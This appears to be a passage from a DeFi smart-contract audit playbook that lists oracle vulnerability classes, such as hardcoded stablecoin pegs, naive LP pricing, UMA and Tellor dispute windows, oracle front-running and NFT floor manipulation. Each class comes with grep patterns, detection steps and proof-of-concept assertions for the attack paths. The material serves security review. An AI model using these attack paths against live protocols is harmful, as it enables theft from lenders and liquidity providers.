- **Edge angle (why it hides):** Reviewers treat `convertToAssets` as a clean, read-only oracle and never model who can move the numerator. A direct ERC-20 `transfer` into the vault (no `deposit` call, no shares minted) raises `totalAssets` without increasing `totalSupply` → the rate jumps → if a lending market reads that rate to value collateral, an attacker over-borrows. For `cToken.exchangeRateStored()` the value is NOT interest-accrued (stale vs `exchangeRateCurrent()`), and Compound-fork bad-debt exploits have shipped from reading the stored variant. For LSTs (wstETH, rETH), the failure mode is rate staleness during a slashing event plus protocols that assume wstETH↔stETH 1:1 at the contract level rather than reading the actual ratio. The distinction between "rate-provider" and "oracle" is the mental gap — the attacker exploits exactly that gap.
- **Detection steps:**
  1. For each rate-read callsite: identify whether `totalAssets` can be moved by a bare `transfer` (direct token send, no `deposit`). Check if the vault implements `totalAssets() = token.balanceOf(address(this))` — if yes, it is donation-manipulable.
  2. Check for OZ-4626 virtual shares defense (`_decimalsOffset`, 1e3 virtual shares): if present, manipulation cost is raised but not eliminated; quantify cost vs extractable value.
  3. For Compound forks: `exchangeRateStored` vs `exchangeRateCurrent` — check which is called; `stored` is free but stale; if protocol reads `stored` before calling `accrueInterest`, the rate can lag for hours.
  4. For LSTs: check if a slashing/depeg sanity band exists; check if the protocol assumes 1:1 wstETH↔stETH anywhere in pricing logic.
  5. Check first-depositor scenario: if the vault has zero shares, can an attacker deposit 1 wei, then donate a large amount, creating a rate of (large + 1 wei) / 1 share → inflated rate used as price?
  6. Confirm victim is a third party (lenders/LPs bearing bad debt), not the attacker themselves.
- **RUN-IT (PoC):**
  Assert: `convertToAssets` rises post-donation; borrow succeeds at 2x+ fair value; lenders bear bad debt.

---

### E5.14 — Hardcoded peg / stablecoin depeg assumption: asset treated as exactly $1 with no feed or no sanity check
- **Finds:** Protocol treats USDC, USDT, DAI, FRAX, or another stablecoin as exactly `$1` — either by hardcoding `price = 1e8` / `price = 1e18` with no feed at all, or by reading a Chainlink stablecoin feed but never checking whether `answer` is within a plausible depeg range (e.g., allows `$0.50` as valid). When the peg breaks, stale or hardcoded prices allow over-borrowing against depegged stablecoins or cause cascading liquidations.
- **Where / trigger:** Grep: `1e8\|1e18\|ONE_USD\|UNIT_PRICE\|1 ether` returned from a `getPrice` function for a token address that maps to USDC/USDT/DAI/FRAX/LUSD. Also grep for `return 1e18;` in any oracle adapter. Secondary: grep for Chainlink stablecoin feed addresses (e.g., USDC/USD `0x8fFfFfd4AfB6115b954Bd326cbe7B4BA576818f6`) without adjacent `require(price >= 0.95e8 && price <= 1.05e8)` bounds. Historical: USDC depeg to $0.87 (March 2023, SVB) was visible on-chain for ~8 hours; protocols that hardcoded $1 allowed $0.87-worth of USDC to borrow $1-worth of ETH.
- **Edge angle (why it hides):** Reviewers consider stablecoin pegs as operational assumptions, not oracle risks. The hardcoded-$1 pattern is almost always intentional by the developer ("USDC is always $1") — and survives code review because it matches the developer's explicit intent. The attack window requires an actual depeg event, which reviewers dismiss as out-of-scope. However, a 13% depeg lasting 8 hours on a protocol with $100M TVL means $13M of under-collateralized borrows are possible if the protocol reads $1. For collateral-side: over-borrow. For debt-side: under-liquidation (healthy positions look riskier than they are when debt stablecoin price rises above $1). The LUSD, FRAX, and DAI cases are structurally different: each has its own peg mechanism that can fail differently.
- **Detection steps:**
  1. List all tokens accepted as collateral or debt assets by the protocol; filter for stablecoins.
  2. For each stablecoin: grep the oracle/pricing contract — is a feed address referenced? If `return 1e8` or `return 1e18` hardcoded, instant finding.
  3. If a feed IS used: read `answer` from the Chainlink stablecoin feed at the current fork block; confirm the protocol enforces `require(answer >= MIN_PARITY && answer <= MAX_PARITY)`.
  4. Simulate depeg: `vm.mockCall` the feed to return `0.87e8`; confirm the protocol either reverts or applies the depegged price correctly.
  5. Check the debt-side separately: if debt is denominated in USDC and USDC rises to $1.02 on the feed, does the protocol accrue extra debt or fail to liquidate healthy-at-$1 positions?
- **RUN-IT (PoC):**
  Assert: borrow exceeds real collateral value by depeg margin; lenders absorb bad debt.

---

### E5.15 — Naive LP-token pricing: `(r0·p0 + r1·p1) / totalSupply` manipulable via reserves
- **Finds:** Protocol prices LP tokens (Uniswap v2, SushiSwap, Balancer, Curve) using the naive formula: `fair_price = (reserve0 * price0 + reserve1 * price1) / totalSupply`. This formula is directly manipulable via flash loans — moving pool reserves within a transaction changes the computed LP price without changing `totalSupply`, allowing over-valuation of LP collateral. The Alpha Finance fair-reserves formula (using the invariant `k = reserve0 * reserve1`, solved for "fair reserves") is the mitigation; absence of it is the finding.
- **Where / trigger:** Grep: `getReserves\|reserve0\|reserve1` combined with `totalSupply` in a division in any oracle/pricing contract. Also grep: `IUniswapV2Pair(lpToken).getReserves()` in collateral valuation. Curve LP: `get_virtual_price()` in older pools (pre-read-only-reentrancy mitigation, checked via `pool.is_killed()` and Curve's locked state). Alpha-Homora v2 suffered LP oracle manipulation ($37.5M, Feb 2021): https://blog.alphafinance.io/alpha-homora-v2-post-mortem/
- **Edge angle (why it hides):** The naive formula looks mathematically correct to a reviewer: it sums the value of both reserves and divides by share count. The manipulation surface is subtle — because reserves move in the SAME transaction as the borrow, the "price" at moment of use reflects the manipulated state, not the pre-manipulation fair value. Reviewers who know this pattern look for a `sqrt(k)` or invariant-based formula but may not recognize that the protocol uses a custom `LpOracle.sol` with the naive formula hidden behind a wrapper. Curve `get_virtual_price()` has a separate read-only reentrancy vector (can be called during a Curve `remove_liquidity` callback while state is mid-update) — distinct from the formula issue but often confused with it.
- **Detection steps:**
  1. For each LP token accepted as collateral: find the oracle contract that values it.
  2. Read the valuation formula — does it call `getReserves()` directly? If yes, is there a `sqrt(k)` / fair-reserves calculation? If no → naive formula, instant candidate.
  3. Confirm `totalSupply` is read from the LP contract (not a protocol-internal counter) — manipulating supply is harder, so attacks focus on reserves.
  4. For Curve LP: check if the protocol reads `get_virtual_price()` inside a function reachable during Curve's remove_liquidity callback; check Curve pool's reentrancy guard status.
  5. Quantify: maximum flash-loan size on the pair, expected reserve move %, resulting LP price delta, extractable borrow. Compare to flash loan cost.
- **RUN-IT (PoC):**
  **Key assertions:** (1) `manipLpPrice > fairLpPrice * 115/100` — naive oracle inflated by WBTC dump; (2) `borrowed > fairBorrow * 110/100` — lending market accepts the over-valued LP. **Mitigation sanity check:** substitute the target oracle with one implementing `fairPrice = 2*sqrt(k*p0*p1)/supply` (Alpha-Finance formula) — assertion (1) should FAIL, confirming the fix. Historical anchor: Alpha Homora v2 ($37.5M): https://blog.alphafinance.io/alpha-homora-v2-post-mortem/

---

### E5.16 — UMA Optimistic Oracle: result read before settlement or without dispute-status check
- **Finds:** Protocol reads a UMA Optimistic Oracle (OO / OOv3) result via `settleAndGetAssertionResult()`, `getPrice()`, or `assertionResolvedCallback()` without verifying the assertion is (1) past its liveness window, (2) NOT currently disputed, and (3) settled (not just proposed). An attacker proposes a favorable value, the protocol reads it before the liveness window closes or before a legitimate dispute resolves, and executes a state change (liquidation, payout, borrow) at the attacker-proposed value.
- **Where / trigger:** Grep: `settleAndGetAssertionResult|getPrice|assertionResolvedCallback|assertTruth|disputeAssertion` in any contract that integrates `OptimisticOracleV3` or `OptimisticOracleV2`. Common protocols using UMA OO: Across Protocol, Polymarket, UMA-backed DAO vaults, some cross-chain bridges. Look for patterns where the callback (`assertionResolvedCallback`) is called and immediately trusts `assertedValue` without checking `disputed` status or liveness.
- **Edge angle (why it hides):** UMA OO is an entirely different oracle MODEL from Chainlink (push) and Pyth (pull) — it has propose/dispute/settle lifecycle with a time window. Reviewers who think in Chainlink/Pyth terms never model the `disputed` state or the liveness window as an attack surface. The attack surface includes: (1) liveness front-run — assert a false value, have the protocol read it before the window closes; (2) under-bonded dispute griefing — dispute every legitimate assertion by paying the bond, causing DoS; (3) reentrancy via `assertTruth`/`settleAndGetAssertionResult` if the protocol modifies state in the callback before the OO call fully completes; (4) disputed value not escalated — if the escalation manager is not set, a dispute just cancels the assertion without escalating, and the protocol may have no fallback. No public single-exploit URL specifically for UMA OO lifecycle bug, but the vector is structural and documented in UMA's own security docs.
- **Detection steps:**
  1. Identify the UMA OO integration: look for `OptimisticOracleV3` / `OptimisticOracleV2` imports or interface calls.
  2. Trace every callsite that reads an assertion result: does it call `getAssertion().settled` before trusting the value? Does it call `getAssertion().disputed`?
  3. Check the liveness window set by the protocol (`defaultLiveness` or per-assertion `liveness`) — is it long enough for a legitimate dispute (UMA recommends ≥2h, ideally 24h+ for high-value assertions)?
  4. Check the `assertionResolvedCallback` implementation: does the protocol execute critical logic (transfer, liquidation) inside the callback? If yes, model reentrancy via the OO's settlement call.
  5. Check what happens when an assertion IS disputed: does the protocol have a fallback price? Does it pause? Or does it revert to an uninitialized/zero state?
  6. Check the escalation manager: is one set? If not, a dispute simply cancels without escalation → DoS on the disputed assertion with no resolution path.
- **RUN-IT (PoC):**
  Assert: protocol accepts an unresolved (within liveness window) assertion as price; state-change executes. Note: a legitimate disputer could have filed during the liveness window — the protocol should NOT have allowed the read before settlement.

---

### E5.17 — Tellor / dispute-based push oracle: submit-favorable-value-then-exit-before-dispute
- **Finds:** Protocol reads a Tellor oracle value without verifying the value is past its dispute window (typically 12 hours) and without checking it was not disputed. A Tellor reporter can submit a favorable value, the protocol reads it immediately, and the reporter exits (repays stake) before the dispute window closes. Alternatively, any party can submit a dispute to cancel a legitimate value, causing DoS on the protocol.
- **Where / trigger:** Grep: `ITellor|UsingTellor|getDataBefore|getCurrentValue|retrieveData` in any pricing/oracle contract. Tellor is used by several protocols as an alternative to Chainlink on chains where Chainlink coverage is thin. Look for patterns where the protocol reads `getDataBefore(queryId, block.timestamp)` without checking `_timestampRetrieved` is at least 12 hours old (the minimum dispute window). Also check: is `isInDispute(queryId, timestamp)` called before trusting the value?
- **Edge angle (why it hides):** Tellor has a reputation system with staked reporters and a dispute mechanism — reviewers treat it as "has economic security, therefore safe." The nuance is that the dispute window is a RACE: a reporter submits a value, it is immediately readable, but a disputer has 12 hours to challenge it. If the protocol reads during the 12-hour window, it is reading an unconfirmed value. The attack: reporter submits favorable (manipulated) price, protocol reads it within seconds, state-change executes, reporter disputes their own submission to erase evidence (or just waits — the value was already consumed). Tellor's own integration docs explicitly warn: "Use `getDataBefore` with a timestamp older than the dispute window." Structural, no single canonical exploit URL.
- **Detection steps:**
  1. Find all Tellor `getCurrentValue` or `getDataBefore` calls.
  2. For `getDataBefore(queryId, block.timestamp)`: this returns the most recent value before NOW — which may be seconds old and disputable. Flag immediately.
  3. Correct pattern: `getDataBefore(queryId, block.timestamp - DISPUTE_WINDOW)` where `DISPUTE_WINDOW >= 43200` (12 hours). Check if this pattern is used.
  4. Check: is `isInDispute(queryId, _timestampRetrieved)` called after retrieving the value? If not, a disputed (invalid) value can still be consumed.
  5. Check minimum report frequency: if Tellor reporters are sparse for a given feed, the last non-disputable value may be 24h+ old — combined with E5.1-class staleness.
- **RUN-IT (PoC):**
  Assert: value submitted within dispute window is readable and accepted by protocol; overborrow confirmed.

---

### E5.18 — Cross-chain price relay: bridged/mirrored feed staleness and source-manipulation
- **Finds:** Protocol on Chain B reads a price that was pushed from Chain A via a cross-chain message (LayerZero, CCIP, Hyperlane, Wormhole, or a bespoke keeper). The price relay has TWO staleness vectors: (1) the source feed on Chain A may itself be stale when the message was sent, (2) the message may have been delayed in transit (bridge congestion, keeper inactivity), making the price doubly stale by the time it is consumed on Chain B. Additionally, if the source oracle on Chain A is manipulable (e.g., an AMM-TWAP), the attacker manipulates Chain A's price, waits for it to propagate, and exploits Chain B's protocol.
- **Where / trigger:** Grep: `ILayerZeroReceiver|IAny2EVMMessageReceiver|IWormholeReceiver|onMessage|receivePrice|updatePrice` in any oracle or pricing contract. Also grep: `latestPrice\|lastUpdated\|bridgedPrice` — any variable that stores a price received from off-chain or cross-chain. Look for keeper-based relays: a Gelato/Chainkeeper task that reads Chain A and posts to Chain B — the keeper delay is unchecked.
- **Edge angle (why it hides):** Reviewers audit Chain B in isolation and see "oracle has a timestamp" — they check staleness against `block.timestamp` and it passes (the timestamp was recently bridged). They miss that the BRIDGED timestamp is the message's Chain A emission time, not the source oracle's update time. Two-hop staleness: `sourceOracleAge + bridgeDelay`. A Chainlink feed on Arbitrum can be 59min stale when bridged to a hypothetical Chain B; add 30min bridge delay → 89min total staleness. If the Chain B staleness threshold is 90min, the check passes with 1min to spare, but the price is 89min old. Cross-link: E13 (cross-chain) for bridge architecture; this child owns the ORACLE PRICE specifically.
- **Detection steps:**
  1. Identify all price sources that are received from a cross-chain message (look for `_lzReceive`, `_execute`, `receiveMessage` setting a price variable).
  2. For each: trace back to the source oracle on the originating chain — what is its native heartbeat?
  3. Check: does the destination staleness threshold account for BOTH source heartbeat AND bridge delay? `threshold >= sourceHeartbeat + maxBridgeDelay + buffer`.
  4. Check: is the bridged timestamp the oracle's `updatedAt` (good) or the message emission timestamp (misleading — could be stale oracle + fresh message)?
  5. Assess if source oracle is manipulable (AMM-TWAP, spot): can an attacker manipulate Chain A's price, force-relay it, and exploit Chain B before the arbitrage closes?
  6. Check keeper liveness: if a keeper relays the price, what happens if keeper is down for 2h? Is there a circuit breaker on Chain B?
- **RUN-IT (PoC):**
  Assert: bridged price is stale beyond a safe threshold; borrow succeeds. Cross-link E13 for full bridge architecture review.

---

### E5.19 — Oracle-update OEV front-run: backrun the Chainlink heartbeat-update tx to extract value at the about-to-change price
- **Finds:** Chainlink oracle updates are visible in the public mempool (on non-private-relay networks) before they land. An attacker who sees the pending `transmit()` call containing a price update can frontrun it with a position (deposit, borrow, LP entry) at the CURRENT (pre-update) price, then let the oracle update execute, then exit at the new price — extracting the price delta at the protocol's expense. This is the Oracle Extractable Value (OEV) attack, distinct from simple staleness: the oracle IS live and about to update, but the attacker captures the jump.
- **Where / trigger:** Any protocol where oracle price changes create profitable entry/exit opportunities: lending markets (a price drop → liquidatable positions become profitable to liquidate at old price), perps protocols (price jump → arbitrage between protocol price and market price), AMMs that read oracles for concentrated liquidity rebalancing. The attack is most profitable on protocols where a single Chainlink update triggers a large repricing event (e.g., low-heartbeat feed, high-volatility asset, large open interest).
- **Edge angle (why it hides):** Staleness checks (E5.1) and heartbeat checks (E5.12) are about the PAST — the oracle hasn't updated recently. OEV is about the FUTURE — the oracle is ABOUT to update, and the value delta in that update is extractable. Reviewers auditing oracle code never model the mempool visibility of oracle updates as an attack vector. The mitigation (OEV capture mechanisms like API3's OEV relay, EigenLayer AVS-based private relays, or commit-reveal for price consumption) is protocol-level, not code-level — making it harder to flag in a standard code review. Highest impact: protocols where liquidations are oracle-triggered and the liquidation reward is paid from the protocol (not the borrower) — a frontrun that liquidates a position just before the oracle lands means the attacker liquidates at the old price and immediately profits from the new price.
- **Detection steps:**
  1. Identify the oracle update mechanism: is it a Chainlink `transmit()` call (public mempool), or a private relay (Flashbots, OEV-aware relay)? If public: OEV vector exists.
  2. Check: does the protocol have any mechanism to delay price consumption after an oracle update (e.g., a 1-block delay)? If no: any oracle update is immediately exploitable.
  3. Quantify the OEV per heartbeat update: `OEV = (price_delta / old_price) × max_liquidatable_value`. If > gas cost of frontrun bundle: profitable.
  4. Check if the protocol uses API3 OEV relay or similar — if yes, OEV is recaptured (by the protocol/DAO), reducing external extraction but not eliminating it entirely.
  5. On perps/options protocols: check whether funding rate or settlement price is computed from a single oracle snapshot — if yes, every oracle update is a potential sandwich.
- **RUN-IT (PoC):**
  Assert: position becomes liquidatable exactly when oracle updates; liquidation extracts OEV. Note: in production this is a bundle (frontrun `transmit()` + execute `liquidate()`), demonstrated here sequentially for clarity.

---

### E5.20a — Chronicle Protocol whitelist revert (DoS on non-authed caller)
- **Finds:** Chronicle Protocol oracles (`IChronicle` / `IScribe`) gate reads behind an on-chain whitelist. A non-whitelisted caller receives a hard revert from `chronicle.read()` — or, in certain deployments, a silent `0` return. Any protocol that calls Chronicle without `chronicle.kiss(address(this))` being executed by the oracle admin, or without a try/catch fallback, is permanently DoS'd on all oracle reads.
- **Where / trigger:** Grep: `IChronicle|IScribe|chronicle` in any oracle or pricing contract. Check: is the protocol's address in Chronicle's authed set? Call `chronicle.authed(address(protocol))` on a live fork — returns `1` if whitelisted, `0` if not. A `0` means every `chronicle.read()` call reverts in production.
- **Edge angle (why it hides):** Chronicle's interface is identical in signature to a Chainlink feed wrapper — `read()` returns a `uint256` price. The whitelist restriction is an administrative fact-of-life, invisible from the ABI, and frequently lost between dev-deploy and mainnet-deploy. Developers test on a forked mainnet where they ARE whitelisted, then deploy a new proxy address that is not. Silent DoS on all price reads.
- **Detection steps:**
  1. Identify all `IChronicle` / `IScribe` callsites.
  2. On a mainnet fork: call `chronicle.authed(address(victimProtocol))` — 0 = not whitelisted.
  3. If `0`: simulate any protocol function that calls `chronicle.read()` — confirm it reverts.
  4. Check whether the protocol wraps the call in `try/catch`; if not, ALL oracle-dependent operations are bricked.
  5. Check if a silent-zero path exists (some Chronicle versions return 0 instead of reverting for unauthed callers) — confirm `require(price > 0)` is present.
- **RUN-IT (PoC):**
  Assert: `chronicle.authed` returns 0 AND the downstream protocol call reverts.

---

### E5.20b — Switchboard (EVM) pull oracle: staleness not validated on returned value
- **Finds:** Switchboard EVM pull oracle (`ISwitchboard.getLatestValue(aggregatorKey)`) returns `(int256 value, uint256 updatedAt)`. Protocols that read `value` without checking `block.timestamp - updatedAt <= MAX_STALENESS` accept arbitrarily stale Switchboard data. Switchboard's update model (push-or-pull via keepers) means feeds can go hours without update on low-activity chains, silently returning stale prices.
- **Where / trigger:** Grep: `ISwitchboard|getLatestValue|switchboard` in oracle/pricing contracts. Check: is `updatedAt` destructured and compared to `block.timestamp - threshold`? Grep `aggregatorKey` strings — they are case-sensitive hex or ASCII identifiers; a wrong key returns a zero value silently.
- **Edge angle (why it hides):** Switchboard looks superficially like Chainlink (`getLatestValue` ≈ `latestAnswer`) and reviewers who know to check Chainlink staleness apply the same logic to `latestAnswer` but skip `getLatestValue`. Additionally, Switchboard key strings are non-obvious (e.g., `bytes32` aggregator keys vs Chainlink feed addresses), so reviewers may not realize a misspelled key silently returns `(0, 0)` — which passes any `> 0` guard on `updatedAt` only if the code checks `updatedAt > 0` rather than `block.timestamp - updatedAt <= MAX_STALENESS`.
- **Detection steps:**
  1. Find all `ISwitchboard.getLatestValue` calls.
  2. Confirm `updatedAt` is compared: `require(block.timestamp - updatedAt <= MAX_STALENESS)`.
  3. If `MAX_STALENESS` is absent or > 3600: flag.
  4. Call `switchboard.getLatestValue(aggregatorKey)` on a live fork with the exact key string used by the protocol — confirm it returns a non-zero, non-stale value. A zero-value return exposes a key-mismatch bug.
  5. Warp time: `vm.warp(block.timestamp + MAX_STALENESS + 1)` → confirm oracle reverts (if check present) or returns stale silently (if absent).
- **RUN-IT (PoC):**
  Assert: `block.timestamp - updatedAt > 3600` AND protocol does not revert; borrow executes at stale price.

---

### E5.20c — DIA / Band Protocol string-key mismatch: wrong key returns zero price silently
- **Finds:** DIA Oracle (`IDIAOracleV2.getValue(string key)`) and Band Protocol (`IStdReference.getReferenceData(string base, string quote)`) identify price feeds by case-sensitive string keys. A key string that differs from the registered deployment key — by case (`"eth/usd"` vs `"ETH/USD"`), by separator (`"ETH-USD"` vs `"ETH/USD"`), or by canonical naming (`"WETH/USD"` vs `"ETH/USD"`) — returns `(0, 0)` silently. A protocol that does not `require(price > 0)` after the lookup uses a zero price for collateral valuation or liquidation triggers.
- **Where / trigger:** Grep: `IDIAOracleV2|getValue|IStdReference|getReferenceData|getDIAPrice` in oracle/pricing contracts. Extract every key string literal. For DIA: keys are registered at deploy time and listed on docs.diadata.org — compare the protocol's key strings to the deployed key set. For Band: keys follow `BASE/QUOTE` with canonical uppercase symbols.
- **Edge angle (why it hides):** DIA and Band are rarely used on Ethereum mainnet but common on Polygon, BSC, Avalanche, and app-chains. Reviewers unfamiliar with these providers assume string lookups behave like Chainlink address lookups — they do not. Zero-price is returned silently without revert, passing any `try/catch` or simple `!= 0` guard if the guard is missing. A zero price used as collateral value either bricks all borrows (division-by-zero) or allows infinite borrow (if the zero propagates through as unchecked).
- **Detection steps:**
  1. Extract all string keys passed to `getValue` / `getReferenceData`.
  2. For DIA: query `diaOracle.getValue(key)` on a live fork. If `(0, 0)` → key mismatch.
  3. For Band: query `bandOracle.getReferenceData(base, quote)`. Check `base` and `quote` are uppercase, match Band's canonical list (https://docs.bandprotocol.com/band-standard-dataset/supported-blockchains).
  4. Confirm the protocol enforces `require(price > 0)` after the lookup — if absent, a key mismatch silently delivers `0`.
  5. For DIA: also check `timestamp` field in the returned tuple — DIA timestamps can be stale if the asset is inactive.
- **RUN-IT (PoC):**
  Assert: wrong key string returns `(0, 0)` from DIA; downstream effect is either DoS or infinite borrow.

---

### E5.20d — Chainlink `answeredInRound` completeness check missing
- **Finds:** `AggregatorV3Interface.latestRoundData()` returns five values: `(roundId, answer, startedAt, updatedAt, answeredInRound)`. The Chainlink documentation specifies `require(answeredInRound >= roundId)` as a safety check: if `answeredInRound < roundId`, the oracle completed a round using data from a prior round — the answer is a carryover from a previous observation and is potentially stale or incorrect. Protocols that destructure only `(, answer,,,)` or `(,answer,,,updatedAt)` without checking `answeredInRound` silently accept carryover-round answers.
- **Where / trigger:** Grep: `latestRoundData` across all oracle callsites. For each: check whether all five return values are destructured and `answeredInRound >= roundId` is enforced. Common failure pattern: `(, int256 price, , uint256 updatedAt,) = feed.latestRoundData();` — `answeredInRound` is discarded entirely.
- **Edge angle (why it hides):** The `answeredInRound` check is mentioned in Chainlink docs but is the least-checked of the three standard Chainlink validations (staleness, minAnswer/maxAnswer, answeredInRound). Most code examples online omit it. An incomplete round can slip through staleness checks (the `updatedAt` timestamp may be recent even when the answer is a carryover). The scenario is rare in practice (Chainlink rarely produces it on mainnet) but exists and is exploitable: carryover-round answers may lock in a prior price during a rapid price movement.
- **Detection steps:**
  1. List every `latestRoundData` callsite.
  2. Check five-value destructuring and `require(answeredInRound >= roundId)`.
  3. If `answeredInRound` is discarded: flag as LOW–MEDIUM (low-probability but documented risk).
  4. Cross-check with E5.1 (staleness) — both should be present; missing one or the other is still a finding.
  5. For protocols that use a custom oracle wrapper: check if the wrapper re-exposes `answeredInRound` or silently drops it.
- **RUN-IT (PoC):**
  Assert: mocked `answeredInRound < roundId` is accepted by the protocol without reverting.

---

### E5.20e — Chainlink negative-answer wrap-around: `int256 → uint256` cast without sign guard
- **Finds:** `AggregatorV3Interface.latestRoundData()` returns `int256 answer`. For derivative/inverse assets, structured-product feeds, or rate feeds, `answer` can legitimately be negative. Casting `int256(-1)` to `uint256` wraps to `type(uint256).max` (2^256 - 1 ≈ 1.16×10^77). A protocol that does `uint256(int256(answer))` without `require(answer > 0)` uses `type(uint256).max` as a price — enabling unlimited borrowing against any collateral.
- **Where / trigger:** Grep: `int256.*latestRoundData|int256 answer|int256 price` followed by a `uint256(...)` cast anywhere in the oracle/pricing path. Check: is `require(answer > 0)` or `if (answer <= 0) revert()` present before the cast? Also check: any custom oracle adapter or `SafeCast` usage that converts without sign validation.
- **Edge angle (why it hides):** Reviewers see the `uint256(answer)` cast and assume Chainlink answers are always non-negative for price feeds — they ARE for most USD/ETH pairs. The negative-value trap materializes for: (1) inverse ETF / short tokens (e.g., if such a feed ever exists), (2) interest-rate swap feeds (already deployed), (3) custom aggregators that report signed deltas. A protocol that plans to add new asset classes may ship with the bug latent — it surfaces the moment a signed feed is onboarded.
- **Detection steps:**
  1. Find every `uint256(int256(answer))` or `uint256(answer)` cast after `latestRoundData`.
  2. Confirm `require(answer > 0, "negative price")` precedes each cast.
  3. List all Chainlink feeds used: for each, look up whether it is documented as returning signed values (Chainlink rate feeds, spread feeds, or CFTC commodity feeds can be signed).
  4. If `require(answer > 0)` is absent and ANY future feed for this protocol could go negative: tag as LOW (latent) now, CRITICAL if a signed feed is already onboarded.
- **RUN-IT (PoC):**
  Assert: `price == type(uint256).max` when feed returns -1 and no sign guard is present.

---

### E5.21 — Committee / medianizer oracle: single-signer skew, stale OSM window, governance-controlled feed list
- **Finds:** Committee-style oracles (MakerDAO OSM / medianizer, Liquity median-of-N LUSD oracle, multi-signer median aggregators) compute a price from a set of signed submissions and take the median. Attack surfaces: (1) **One-signer-down skews the median** — if N=5 and one signer goes offline, the median is now the mid-point of 4 values; an adversarial signer can move the result by submitting an extreme value that becomes the new median when only 4 active signers remain; (2) **OSM one-hour delay window** — MakerDAO's OSM delays price updates by one epoch (1h); an attacker who knows the next OSM price (by reading the `next` slot of the OSM contract before it is `poke()`d) can front-run the update, creating an arbitrage between current DAI/collateral rates and the about-to-land price; (3) **Governance-controlled feed list** — the set of authorized signers is governance-controlled; a governance attack or malicious proposal can add a compromised signer and then use it to submit extreme values that skew the median.
- **Where / trigger:** Grep: `OSM|Median|IMedianizer|peek|peep|poke|quorum|IChainlinkLike` in protocols that integrate MakerDAO-derived oracles. Liquity: grep `IPriceFeed|lastGoodPrice|fetchPrice|_bothOraclesLiveAndUnbrokenAndSimilarPrice`. Multi-sig medians: grep `IMedian|read|peek|quorum` in any oracle aggregator that takes a signed array. OSM: the `next` price slot is readable — `bytes32 next = vm.load(address(osm), bytes32(uint256(4)))` reads the upcoming price before it is publicly visible.
- **Edge angle (why it hides):** Reviewers think "median = robust" and stop. The one-signer-down asymmetry is subtle: median of [100, 100, 100, 100, 100] = 100; median of [100, 100, 100, 100, 9999] (one signer went rogue) = 100. But median of [100, 100, 100, 9999] (one went offline, one went rogue) = 100.5 → attacker can move it. The OSM `next`-slot front-run is missed because reviewers see "OSM = protection via delay" and never model the delay as a front-run window. Governance-feed-list attacks map to the E6 priv-esc cluster but are missed by E5 reviewers who treat the feed list as immutable.
- **Detection steps:**
  1. Identify the oracle model: is it OSM-based (grep `hop`, `next`, `poke`)? Median-of-N (grep `quorum`, `IMedianizer.read`)?
  2. **One-signer-down:** read `quorum` from the medianizer; check: if `quorum - 1` signers submit, can one rogue signer in that subset move the median by >5%? Calculate: for `n` active signers and 1 rogue, the rogue controls the result when they are at the median position.
  3. **OSM front-run:** call `vm.load(address(osm), bytes32(uint256(4)))` (the `next` slot) on a fork — this is the upcoming price. Compare to current: if delta > 5%, quantify the front-run profit.
  4. **Governance feed list:** who can add/remove signers? Is it a timelock-guarded multisig? Check minimum timelock delay vs realistic governance attack timeline.
  5. **Liquity multi-oracle:** read `_bothOraclesLiveAndUnbrokenAndSimilarPrice` logic — if one oracle (Chainlink or Tellor) is flagged as broken, Liquity falls back to the last-good-price; an attacker who can break one oracle and then waits until the last-good-price is favorable gains an OSM-like delayed-price advantage.
- **RUN-IT (PoC):**
  **Key assertions:** (1) `nextPrice` is readable from OSM storage before `poke()` executes; (2) a position that was healthy at `curPrice` becomes liquidatable at `nextPrice`; (3) front-running `poke()` with `liquidate()` extracts the price-delta profit.

---

### E5.22 — NFT floor-price oracle: thin-market wash-trading, Chainlink NFT feed staleness, and floor-vs-appraisal conflation
- **Finds:** NFT-collateral lending protocols (BendDAO, JPEG'd, Blur-Blend, NFTfi, Arcade.xyz, Gondi) value NFT collateral using floor-price oracles — either an on-chain aggregator (Chainlink NFT floor feeds, Spice Finance oracle) or a custom snapshot mechanism. Three distinct attack surfaces: (1) **Wash-trading the floor** — execute a controlled sale of a low-value NFT in the collection at an inflated price to move the floor oracle, then borrow against unrelated NFTs in the same collection at the inflated floor; (2) **Chainlink NFT floor-feed staleness** — Chainlink NFT floor feeds (e.g., CryptoPunks, BAYC) update less frequently than price feeds (daily vs. hourly heartbeat) and the staleness check must use a looser threshold; a tight threshold causes DoS, a loose one allows 23h stale floors; (3) **Floor-vs-appraisal conflation** — a protocol that uses `floor_price * collection_discount` as the appraisal for a SPECIFIC tokenId ignores rarity; the floor is the MINIMUM price in the collection, not the expected price of a rare trait NFT — but from the attacker's side, a floor-priced loan against a floor-priced NFT should be fine; the real issue is the reverse: a protocol that uses floor price to LIQUIDATE where the actual secondary price is below floor (illiquid market).
- **Where / trigger:** Grep: `floorPrice|getFloorPrice|IFloorOracle|INFTOracle|bayc|cryptopunks|floor` in oracle/pricing/lending contracts. Grep: `Chainlink NFT` feed addresses: CryptoPunks ETH/USD = `0x01B6710B01cF3dd8Ae64243097d91aFb03728Df` (Ethereum mainnet). For BendDAO: `ILendPoolAddressesProvider.getLendPool()` → `ILendPool.getReserveData()` traces to `INFTPriceOracle`. For JPEG'd: grep `JPEGOracle|floorOracle`.
- **Edge angle (why it hides):** NFT oracles are an entirely different oracle CLASS that standard DeFi oracle checklists (E5.1–E5.12) do not address. Reviewers familiar with ERC-20 token oracles do not model: the thin secondary market for NFTs (a single sale at 2x floor moves the floor in many aggregators), the daily heartbeat vs hourly (making E5.1 checks incomplete), the fact that NFT floor prices are non-continuous (no AMM, only OTC sales), or the impossibility of collateral seizure if the actual bid-side is below floor (illiquid liquidation). Wash-trading to manipulate a Chainlink NFT feed has been demonstrated in practice — the mechanism is public knowledge (Crypto Twitter, 2022 BendDAO liquidity crisis).
- **Detection steps:**
  1. Identify the floor-price data source: Chainlink NFT feed? Custom snapshot (e.g., OpenSea API relayed by keeper)? On-chain aggregator (Reservoir, Spice)?
  2. **Wash-trade surface:** how many sales are required to move the floor? If 1 sale can move it (thin collection), and the protocol uses the new floor immediately after settlement (no delay), the attack is trivially profitable. Check: does the oracle use TWAP over sales? Median of N recent sales? Or last-sale floor?
  3. **Chainlink NFT feed staleness:** call `feed.latestRoundData()` and check `updatedAt` against the documented heartbeat (daily for NFT floors). Confirm the protocol uses a staleness threshold ≥ 26h (not ≤ 3600 as for price feeds).
  4. **Liquidation at floor in illiquid market:** check if the protocol liquidates at floor price or at actual auction outcome. If floor-based, and the floor is above actual bid, the protocol will not be able to sell the collateral to cover the loan — bad debt.
  5. Quantify wash-trade cost: cheapest NFT in the collection × 1 sale = cost to move floor. Compare to: max LTV × floor price × number of borrows = extractable.
